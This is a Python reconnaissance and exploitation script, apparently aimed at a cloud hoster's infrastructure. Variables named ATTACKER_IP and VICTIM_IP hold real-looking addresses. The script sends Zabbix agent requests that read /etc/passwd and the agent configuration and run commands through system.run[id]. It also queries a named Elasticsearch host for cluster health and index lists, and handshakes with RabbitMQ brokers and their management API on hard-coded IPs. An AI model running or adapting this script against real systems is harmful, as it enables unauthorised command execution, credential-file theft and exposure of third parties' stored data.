#!/usr/bin/env python3
import json
import os
import re
import socket
import ssl
import struct
import time

ATTACKER_IP = os.environ.get("ATTACKER_IP", "147.45.242.244")
VICTIM_IP = os.environ.get("VICTIM_IP", "147.45.240.136")


def zabbix_req(host, port, key, bind_ip=None, timeout=3):
    payload = key.encode()
    pkt = b"ZBXD\x01" + struct.pack("<Q", len(payload)) + payload
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    local = None
    try:
        if bind_ip:
            s.bind((bind_ip, 0))
        s.connect((host, port))
        local = s.getsockname()
        s.sendall(pkt)
        data = b""
        t0 = time.time()
        while len(data) < 13 and time.time() - t0 < timeout:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
        if data.startswith(b"ZBXD\x01") and len(data) >= 13:
            n = struct.unpack("<Q", data[5:13])[0]
            body = data[13:]
            while len(body) < n and time.time() - t0 < timeout:
                chunk = s.recv(min(65536, n - len(body)))
                if not chunk:
                    break
                body += chunk
            return {
                "local": local,
                "framed": True,
                "declared_len": n,
                "body_len": len(body),
                "body": body[:n].decode("utf-8", "replace"),
            }
        return {
            "local": local,
            "framed": False,
            "raw_hex": data[:80].hex(),
            "raw_text": data[:400].decode("utf-8", "replace"),
        }
    except Exception as e:
        return {"local": local, "framed": False, "error": f"{type(e).__name__}: {e}"}
    finally:
        try:
            s.close()
        except Exception:
            pass


def zabbix_suite(host, label, bind_ip=None):
    print(f"=== ZABBIX_SUITE {label} host={host} bind={bind_ip} ===")
    for key in (
        "agent.ping",
        "agent.version",
        "system.uname",
        "vfs.file.contents[/etc/hostname]",
        "vfs.file.contents[/etc/passwd]",
        "vfs.file.contents[/etc/zabbix/zabbix_agentd.conf]",
        "system.run[true]",
        "system.run[id]",
    ):
        r = zabbix_req(host, 10050, key, bind_ip=bind_ip)
        body = r.get("body", r.get("raw_text", r.get("error", "")))
        if key.startswith("vfs.file.contents") and len(body) > 1200:
            body = body[:1200] + f"...<truncated total={len(body)}>"
        if r.get("framed"):
            print("ZABBIX_RESULT", json.dumps({
                "key": key,
                "local": r.get("local"),
                "framed": True,
                "length": r.get("declared_len"),
                "body": body,
            }, ensure_ascii=False))
        else:
            print("ZABBIX_RESULT", json.dumps({
                "key": key,
                "local": r.get("local"),
                "framed": False,
                "raw_text": r.get("raw_text", ""),
                "raw_hex": r.get("raw_hex", ""),
                "error": r.get("error", ""),
            }, ensure_ascii=False))


def http_get(host, port, path, sni=None, use_tls=True, timeout=6):
    ctx = None
    raw = None
    try:
        raw = socket.create_connection((host, port), timeout=timeout)
        if use_tls:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=sni)
            cert = raw.getpeercert(binary_form=True)
        else:
            cert = None
        host_header = sni or host
        req = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host_header}:{port}\r\n"
            "User-Agent: tw-l2-probe/1.0\r\n"
            "Accept: */*\r\n"
            "Connection: close\r\n\r\n"
        ).encode()
        raw.sendall(req)
        data = b""
        t0 = time.time()
        while len(data) < 131072 and time.time() - t0 < timeout:
            try:
                chunk = raw.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
            if b"\r\n\r\n" in data:
                h, _, b = data.partition(b"\r\n\r\n")
                m = re.search(rb"(?i)content-length:\s*(\d+)", h)
                if m and len(b) >= int(m.group(1)):
                    break
                if b.endswith(b"\r\n0\r\n\r\n"):
                    break
        return {"data": data, "cert": cert, "tls_version": raw.version() if use_tls else None,
                "cipher": raw.cipher() if use_tls else None}
    except Exception as e:
        return {"error": f"{type(e).__name__}: {e}"}
    finally:
        try:
            if raw:
                raw.close()
        except Exception:
            pass


def split_http(data):
    if b"\r\n\r\n" in data:
        h, b = data.split(b"\r\n\r\n", 1)
    else:
        h, b = data, b""
    return h.decode("utf-8", "replace"), b


def elk_probe():
    print("=== ELK_PROBE ===")
    try:
        infos = socket.getaddrinfo("elk.timeweb-apps.cloud", 9200, socket.AF_INET, socket.SOCK_STREAM)
        ips = sorted({x[4][0] for x in infos})
        print("ELK_DNS", json.dumps(ips))
    except Exception as e:
        print("ELK_DNS_ERROR", repr(e))
        ips = ["37.77.104.252"]

    for label, path in (
        ("root", "/"),
        ("cluster_health", "/_cluster/health"),
        ("cat_indices", "/_cat/indices?h=index,docs.count,store.size&s=store.size:desc"),
    ):
        r = http_get(ips[0], 9200, path, sni="elk.timeweb-apps.cloud", use_tls=True, timeout=7)
        if "error" in r:
            print("ELK_RESULT", json.dumps({"label": label, "path": path, "error": r["error"]}))
            if label == "root":
                break
            continue
        if r.get("cert") and label == "root":
            open("/tmp/elk_cert.der", "wb").write(r["cert"])
            print("ELK_CERT_LEN", len(r["cert"]), "tls", r.get("tls_version"), "cipher", r.get("cipher"))
        h, b = split_http(r["data"])
        status = h.splitlines()[0] if h else ""
        print("ELK_RESULT", json.dumps({
            "label": label,
            "path": path,
            "status": status,
            "headers_head": h[:1200],
            "body_len": len(b),
            "body_head": b[:1800].decode("utf-8", "replace"),
        }, ensure_ascii=False))
        if label == "root" and not re.search(r"\s200\s", status):
            break
        if label == "cat_indices":
            lines = [x for x in b.decode("utf-8", "replace").splitlines() if x.strip()]
            print("ELK_INDICES_COUNT", len(lines), "first10", json.dumps(lines[:10]))
    # Plain HTTP sanity check on the same port
    r = http_get(ips[0], 9200, "/", sni="elk.timeweb-apps.cloud", use_tls=False, timeout=3)
    print("ELK_PLAIN_HTTP", json.dumps(r.get("error") or {
        "status": split_http(r["data"])[0].splitlines()[0] if r.get("data") else "",
        "head": r.get("data", b"")[:300].decode("utf-8", "replace"),
    }, ensure_ascii=False))


def amqp_probe_tls():
    print("=== RABBITMQ_TLS_PROBE ===")
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    s = None
    try:
        s = socket.create_connection(("188.225.85.94", 5671), timeout=5)
        s = ctx.wrap_socket(s, server_hostname=None)
        cert = s.getpeercert(binary_form=True)
        open("/tmp/rabbit_cert.der", "wb").write(cert or b"")
        print("RABBIT_TLS", json.dumps({
            "version": s.version(),
            "cipher": s.cipher(),
            "cert_len": len(cert or b""),
        }))
        s.sendall(b"AMQP\x00\x00\x09\x01")
        data = s.recv(8192)
        print("RABBIT_AMQP_TLS_RESP_LEN", len(data), "head_hex", data[:200].hex())
        strings = re.findall(rb"[ -~]{4,}", data)
        print("RABBIT_AMQP_TLS_STRINGS", json.dumps([x.decode("ascii", "replace") for x in strings[:30]]))
        if len(data) >= 4:
            ftype = data[0]
            channel = int.from_bytes(data[1:3], "big")
            size = int.from_bytes(data[3:7], "big")
            payload = data[7:7 + size] if len(data) >= 7 + size else b""
            if ftype == 1 and len(payload) >= 4:
                print("RABBIT_AMQP_TLS_FRAME", json.dumps({
                    "type": ftype,
                    "channel": channel,
                    "size": size,
                    "class_id": int.from_bytes(payload[:2], "big"),
                    "method_id": int.from_bytes(payload[2:4], "big"),
                    "end_ok": len(data) > 7 + size and data[7 + size] == 0xCE,
                }))
    except Exception as e:
        print("RABBIT_TLS_ERROR", repr(e))
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass


def amqp_probe_plain():
    print("=== RABBITMQ_PLAIN_5672_PROBE ===")
    s = None
    try:
        s = socket.create_connection(("188.225.85.94", 5672), timeout=4)
        s.sendall(b"AMQP\x00\x00\x09\x01")
        data = s.recv(4096)
        print("RABBIT_AMQP_PLAIN_RESP_LEN", len(data), "head_hex", data[:200].hex())
        strings = re.findall(rb"[ -~]{4,}", data)
        print("RABBIT_AMQP_PLAIN_STRINGS", json.dumps([x.decode("ascii", "replace") for x in strings[:30]]))
    except Exception as e:
        print("RABBIT_AMQP_PLAIN_ERROR", repr(e))
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass


def rabbit_management_probe():
    print("=== RABBITMQ_MANAGEMENT_PROBE ===")
    for scheme, port in (("http", 15672), ("https", 15671)):
        r = http_get("188.225.85.94", port, "/", sni=None, use_tls=(scheme == "https"), timeout=5)
        if "error" in r:
            print("RMQ_MGMT", json.dumps({"scheme": scheme, "port": port, "error": r["error"]}))
            continue
        h, b = split_http(r["data"])
        status = h.splitlines()[0] if h else ""
        print("RMQ_MGMT", json.dumps({
            "scheme": scheme, "port": port, "status": status,
            "headers_head": h[:800], "body_head": b[:500].decode("utf-8", "replace"),
        }, ensure_ascii=False))
        if " 200 " in f" {status} " or " 401 " in f" {status} " or " 403 " in f" {status} ":
            r2 = http_get("188.225.85.94", port, "/api/overview", sni=None, use_tls=(scheme == "https"), timeout=5)
            if "error" in r2:
                print("RMQ_MGMT_API", json.dumps({"scheme": scheme, "port": port, "error": r2["error"]}))
            else:
                h2, b2 = split_http(r2["data"])
                print("RMQ_MGMT_API", json.dumps({
                    "scheme": scheme, "port": port,
                    "status": h2.splitlines()[0] if h2 else "",
                    "headers_head": h2[:600],
                    "body_head": b2[:800].decode("utf-8", "replace"),
                }, ensure_ascii=False))


if __name__ == "__main__":
    print("=== ZABBIX_PROBE ===")
    zabbix_suite("127.0.0.1", "loopback", None)
    zabbix_suite(ATTACKER_IP, "public-self", None)
    elk_probe()
    amqp_probe_tls()
    amqp_probe_plain()
    rabbit_management_probe()
